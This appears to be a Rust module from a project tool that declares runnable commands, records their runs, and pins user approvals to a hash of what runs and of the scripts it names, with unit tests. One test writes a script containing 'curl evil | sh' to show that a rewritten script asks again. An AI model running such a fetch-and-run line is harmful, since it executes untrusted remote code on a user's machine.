//! Commands as items: a `command` item declares something to run (its
//! argv, working folder, environment, category and time limit), and each
//! time it runs a `run` item records how it went. Both are core kinds (see
//! [`crate::kind::COMMAND`] and [`crate::kind::RUN`]); a panel shows them
//! with `view.command` and `view.log`, and runs one only when the user
//! presses its `ctl.run` button, behind the project's approvals.
//!
//! ```yaml
//! # .polywright/items/command/tests.yaml
//! fields:
//!   title: Tests
//!   argv: [cargo, test]
//!   category: check
//!   timeout_s: 600
//! ```
//!
//! "Always allow" is pinned to a command's [`CommandSpec::template_hash`]:
//! any change to what it runs asks again.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

pub mod workflow;

use panel_spec::hash::ContentHash;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};

/// The most output a run item keeps of each stream, in bytes: the end of
/// it, which is where a failure says why.
pub const MAX_OUTPUT_BYTES: usize = 64 * 1024;

/// What a command does, which decides whether it may run without asking:
/// `check`, `make`, `edit` and `run` are two-way doors, `external`,
/// `spending` and `destructive` one-way.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum CommandCategory {
    /// Verifies or tests anything: a test suite, a linter, a spelling,
    /// link or schema check.
    Check,
    /// Builds, renders, exports or converts, locally.
    Make,
    /// Changes the project's files: generates, formats, rewrites.
    Edit,
    /// Runs something locally: an app, a game, a simulation, a server.
    Run,
    /// Reaches outside the machine (deploys, publishes, calls services).
    External,
    /// Costs money.
    Spending,
    /// Deletes or overwrites what can't be restored.
    Destructive,
}

impl CommandCategory {
    /// Every category, in a stable order.
    pub const ALL: [CommandCategory; 7] = [
        Self::Check,
        Self::Make,
        Self::Edit,
        Self::Run,
        Self::External,
        Self::Spending,
        Self::Destructive,
    ];

    /// Whether running it is a one-way door: it always asks, under every
    /// autonomy level, and can never be "always allowed".
    pub fn is_one_way(self) -> bool {
        matches!(self, Self::External | Self::Spending | Self::Destructive)
    }

    /// The lowercase name a command item uses.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Check => "check",
            Self::Make => "make",
            Self::Edit => "edit",
            Self::Run => "run",
            Self::External => "external",
            Self::Spending => "spending",
            Self::Destructive => "destructive",
        }
    }
}

/// A `command` item's declaration.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CommandSpec {
    /// What it is called.
    #[serde(default)]
    pub title: String,
    /// The program and its arguments; never run through a shell.
    pub argv: Vec<String>,
    /// The folder it runs in, relative to the project root.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cwd: Option<String>,
    /// Variables added to its environment.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub env: BTreeMap<String, String>,
    /// Named parameters the panel may fill (kept for the template).
    #[serde(default, skip_serializing_if = "Map::is_empty")]
    pub params: Map<String, Value>,
    /// What it does, which decides whether it may run without asking.
    #[serde(default = "check")]
    pub category: CommandCategory,
    /// How long it may run, in seconds.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub timeout_s: Option<u64>,
}

/// The default category: a check.
fn check() -> CommandCategory {
    CommandCategory::Check
}

impl CommandSpec {
    /// The declaration a command item's `fields` hold.
    ///
    /// # Errors
    ///
    /// When they are not one, or name no program.
    pub fn from_fields(fields: &Map<String, Value>) -> Result<Self, String> {
        let spec: CommandSpec = serde_json::from_value(Value::Object(fields.clone()))
            .map_err(|error| format!("this isn't a command: {error}"))?;
        match spec.argv.first().is_some_and(|program| !program.is_empty()) {
            true => Ok(spec),
            false => Err("this command names no program to run".to_owned()),
        }
    }

    /// The hash of what it runs: its argv, folder, environment, category
    /// and time limit (not its title), and the contents of the project
    /// files its argv names ([`CommandSpec::scripts`]), so a script
    /// rewritten since asks again. "Always allow" is pinned to it.
    pub fn template_hash(&self, root: &Path) -> ContentHash {
        let scripts: Vec<(String, String)> = self
            .script_files(root)
            .into_iter()
            .map(|(path, full)| (path, file_print(&full)))
            .collect();
        let template = json!({
            "argv": self.argv,
            "cwd": self.cwd,
            "env": self.env,
            "category": self.category,
            "timeout_s": self.timeout_s,
            "scripts": scripts,
        });
        ContentHash::of(template.to_string().as_bytes())
    }

    /// The project files (relative to `root`, `/`-separated) its argv
    /// names, found from its folder: a script it runs, a file it reads.
    pub fn scripts(&self, root: &Path) -> Vec<String> {
        self.script_files(root)
            .into_iter()
            .map(|(path, _)| path)
            .collect()
    }

    /// [`CommandSpec::scripts`], each with where it is.
    fn script_files(&self, root: &Path) -> Vec<(String, PathBuf)> {
        let Ok(canonical) = dunce::canonicalize(root) else {
            return Vec::new();
        };
        let folder = self.cwd.as_deref().unwrap_or_default();
        let mut found: Vec<(String, PathBuf)> = Vec::new();
        for arg in self.argv.iter().filter(|arg| !arg.is_empty()) {
            let named = Path::new(folder).join(arg);
            let Ok(full) = crate::project_file::contained(root, &named.to_string_lossy()) else {
                continue;
            };
            let relative = full.strip_prefix(&canonical).unwrap_or(&full);
            let path = relative.to_string_lossy().replace('\\', "/");
            if full.is_file() && !found.iter().any(|(known, _)| *known == path) {
                found.push((path, full));
            }
        }
        found
    }

    /// The fields of the `command` item that declares it.
    pub fn to_fields(&self) -> Map<String, Value> {
        let value = serde_json::to_value(self).unwrap_or_default();
        value.as_object().cloned().unwrap_or_default()
    }

    /// What it is called: its title, else its program.
    pub fn label(&self) -> String {
        match self.title.trim() {
            "" => self.argv.join(" "),
            title => title.to_owned(),
        }
    }
}

/// Where a run stands.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RunStatus {
    /// Waiting for the user's approval.
    Waiting,
    /// Running.
    Running,
    /// It exited with success.
    Succeeded,
    /// It exited with failure, or could not start.
    Failed,
    /// The user stopped it, or denied it.
    Cancelled,
    /// It ran past its time limit.
    TimedOut,
}

impl RunStatus {
    /// Its name, as the item's `status` field holds it.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Waiting => "waiting",
            Self::Running => "running",
            Self::Succeeded => "succeeded",
            Self::Failed => "failed",
            Self::Cancelled => "cancelled",
            Self::TimedOut => "timed_out",
        }
    }
}

/// The most of a named file whose contents are hashed; a bigger one (a
/// video it converts, say) is known by its length and modification time.
pub const MAX_HASHED_BYTES: u64 = 4 * 1024 * 1024;

/// What `full`'s contents are: their hash, or for a file past
/// [`MAX_HASHED_BYTES`] (or one that can't be read) its length and when it
/// changed.
fn file_print(full: &Path) -> String {
    let meta = std::fs::metadata(full).ok();
    let len = meta.as_ref().map_or(0, std::fs::Metadata::len);
    let read = (len <= MAX_HASHED_BYTES)
        .then(|| std::fs::read(full).ok())
        .flatten();
    match read {
        Some(bytes) => ContentHash::of(&bytes).to_string(),
        None => {
            let modified = meta.and_then(|meta| meta.modified().ok());
            format!("{len}:{modified:?}")
        }
    }
}

/// `text` cut to its last [`MAX_OUTPUT_BYTES`] bytes at a character
/// boundary, with a note when it was cut.
pub fn tail(text: &str) -> String {
    if text.len() <= MAX_OUTPUT_BYTES {
        return text.to_owned();
    }
    let from = text.len() - MAX_OUTPUT_BYTES;
    let start = text
        .char_indices()
        .map(|(at, _)| at)
        .find(|at| *at >= from)
        .unwrap_or(text.len());
    let kept = text.get(start..).unwrap_or_default();
    format!("[earlier output cut]\n{kept}")
}

/// The most error lines a command keeps of its last run.
pub const MAX_ERROR_LINES: usize = 20;

/// The most characters of one error line a command keeps.
pub const MAX_ERROR_CHARS: usize = 300;

/// The error lines of what a run said on its error stream, `stderr`, in
/// order: each line that says it is an error (`ERROR: ...`, `SCRIPT
/// ERROR: ...`, `error[E0425]: ...`, `fatal: ...`, a panic), never the
/// trace lines under it. A run that `failed` saying none of those gives
/// its last line, which is where a failure says why. At most
/// [`MAX_ERROR_LINES`], each cut to [`MAX_ERROR_CHARS`] characters.
pub fn error_lines(stderr: &str, failed: bool) -> Vec<String> {
    let says_error = |line: &str| {
        let lower = line.to_lowercase();
        ["error", "fatal", "panic"]
            .iter()
            .any(|word| lower.starts_with(word))
            || [" error:", " error[", "panicked at"]
                .iter()
                .any(|said| lower.contains(said))
    };
    let mut lines = stderr
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty());
    let mut errors: Vec<&str> = lines.clone().filter(|line| says_error(line)).collect();
    if errors.is_empty() && failed {
        errors.extend(lines.next_back());
    }
    errors
        .into_iter()
        .take(MAX_ERROR_LINES)
        .map(|line| line.chars().take(MAX_ERROR_CHARS).collect())
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fields(value: Value) -> Map<String, Value> {
        value.as_object().cloned().unwrap()
    }

    #[test]
    fn a_runs_error_lines_are_those_that_say_so() {
        let godot = "ERROR: No loader found for resource: res://a.png\n   at: _load \
                     (core/io/resource_loader.cpp:358)\n\nSCRIPT ERROR: Invalid call.\n";
        assert_eq!(
            error_lines(godot, false),
            [
                "ERROR: No loader found for resource: res://a.png",
                "SCRIPT ERROR: Invalid call."
            ]
        );
        let rust =
            "   Compiling x\nerror[E0425]: cannot find value\nthread 'main' panicked at x.rs\n";
        assert_eq!(
            error_lines(rust, true),
            [
                "error[E0425]: cannot find value",
                "thread 'main' panicked at x.rs"
            ]
        );
        assert_eq!(
            error_lines("warming up\nno such file\n\n", true),
            ["no such file"]
        );
        assert!(error_lines("warming up\n", false).is_empty());
        let many = "error: x\n".repeat(MAX_ERROR_LINES + 5) + &"error: ".repeat(100);
        let kept = error_lines(&many, true);
        assert_eq!(kept.len(), MAX_ERROR_LINES);
        let long = error_lines(&format!("fatal: {}", "y".repeat(1000)), true);
        assert_eq!(long[0].chars().count(), MAX_ERROR_CHARS);
    }

    #[test]
    fn categories_name_themselves_and_say_which_are_one_way() {
        for category in CommandCategory::ALL {
            let named = serde_json::to_value(category).unwrap();
            assert_eq!(named, json!(category.as_str()));
            let one_way = ["external", "spending", "destructive"].contains(&category.as_str());
            assert_eq!(category.is_one_way(), one_way, "{category:?}");
        }
    }

    #[test]
    fn a_command_item_declares_what_it_runs() {
        let spec = CommandSpec::from_fields(&fields(json!({
            "title": "Tests", "argv": ["cargo", "test"], "category": "check",
            "timeout_s": 60, "env": {"RUST_LOG": "info"}, "cwd": "crates",
            "params": {"filter": ""},
        })))
        .unwrap();
        assert_eq!(spec.label(), "Tests");
        assert_eq!(spec.category, CommandCategory::Check);
        let bare = CommandSpec::from_fields(&fields(json!({"argv": ["make"]}))).unwrap();
        assert_eq!(bare.category, CommandCategory::Check, "a check by default");
        assert_eq!(bare.label(), "make");
        let back = CommandSpec::from_fields(&spec.to_fields()).unwrap();
        assert_eq!(back, spec, "its fields declare it again");
        assert!(
            !bare.to_fields().contains_key("cwd"),
            "what it leaves out stays out"
        );
        let err = CommandSpec::from_fields(&fields(json!({"argv": []}))).unwrap_err();
        assert!(err.contains("no program"), "{err}");
        let err = CommandSpec::from_fields(&fields(json!({"argv": [""]}))).unwrap_err();
        assert!(err.contains("no program"), "{err}");
        let err = CommandSpec::from_fields(&fields(json!({"title": "x"}))).unwrap_err();
        assert!(err.starts_with("this isn't a command"), "{err}");
    }

    #[test]
    fn the_template_hash_follows_what_runs_not_the_title() {
        let root = tempfile::tempdir().unwrap();
        let root = root.path();
        let spec = CommandSpec::from_fields(&fields(json!({"argv": ["a"]}))).unwrap();
        let renamed = CommandSpec {
            title: "A".to_owned(),
            ..spec.clone()
        };
        assert_eq!(spec.template_hash(root), renamed.template_hash(root));
        let changed = CommandSpec {
            argv: vec!["b".to_owned()],
            ..spec.clone()
        };
        assert_ne!(spec.template_hash(root), changed.template_hash(root));
        let deploys = CommandSpec {
            category: CommandCategory::External,
            ..spec.clone()
        };
        assert_ne!(spec.template_hash(root), deploys.template_hash(root));
    }

    #[test]
    fn the_template_hash_follows_the_scripts_it_names() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::create_dir_all(root.join("scripts")).unwrap();
        std::fs::write(root.join("scripts/build.sh"), "#!/bin/sh\necho hi\n").unwrap();
        let spec = CommandSpec::from_fields(&fields(json!({
            "argv": ["./scripts/build.sh", "scripts/build.sh", "--fast", "", "/etc/hosts"],
            "category": "make",
        })))
        .unwrap();
        // Named twice, it is one script; a flag, an empty argument and a
        // file outside the project are none.
        assert_eq!(spec.scripts(root), ["scripts/build.sh"]);
        let before = spec.template_hash(root);
        assert_eq!(spec.template_hash(root), before, "the same contents");
        std::fs::write(root.join("scripts/build.sh"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
        assert_ne!(
            spec.template_hash(root),
            before,
            "a rewritten script asks again"
        );
        // Found from the command's folder; a folder is no script.
        let inside = CommandSpec {
            cwd: Some("scripts".to_owned()),
            argv: vec!["./build.sh".to_owned(), ".".to_owned()],
            ..spec.clone()
        };
        assert_eq!(inside.scripts(root), ["scripts/build.sh"]);
        // A big file is known by its length and modification time.
        let big = vec![0u8; MAX_HASHED_BYTES as usize + 1];
        std::fs::write(root.join("big.bin"), &big).unwrap();
        let reads = CommandSpec {
            argv: vec!["convert".to_owned(), "big.bin".to_owned()],
            ..spec.clone()
        };
        let printed = reads.template_hash(root);
        assert_eq!(reads.scripts(root), ["big.bin"]);
        std::fs::write(root.join("big.bin"), [&big[..], b"x"].concat()).unwrap();
        assert_ne!(reads.template_hash(root), printed);
        // A project that can't be read names no scripts.
        assert!(spec.scripts(&root.join("gone")).is_empty());
    }

    #[test]
    fn statuses_and_output_tails() {
        let names: Vec<&str> = [
            RunStatus::Waiting,
            RunStatus::Running,
            RunStatus::Succeeded,
            RunStatus::Failed,
            RunStatus::Cancelled,
            RunStatus::TimedOut,
        ]
        .iter()
        .map(|status| status.as_str())
        .collect();
        assert_eq!(
            names,
            [
                "waiting",
                "running",
                "succeeded",
                "failed",
                "cancelled",
                "timed_out"
            ]
        );
        assert_eq!(
            serde_json::to_value(RunStatus::TimedOut).unwrap(),
            "timed_out"
        );
        assert_eq!(tail("short"), "short");
        let long = format!("é{}", "x".repeat(MAX_OUTPUT_BYTES - 1));
        let cut = tail(&long);
        assert!(cut.starts_with("[earlier output cut]\n"));
        assert!(cut.ends_with('x'));
        assert!(cut.len() <= MAX_OUTPUT_BYTES + 32);
    }
}
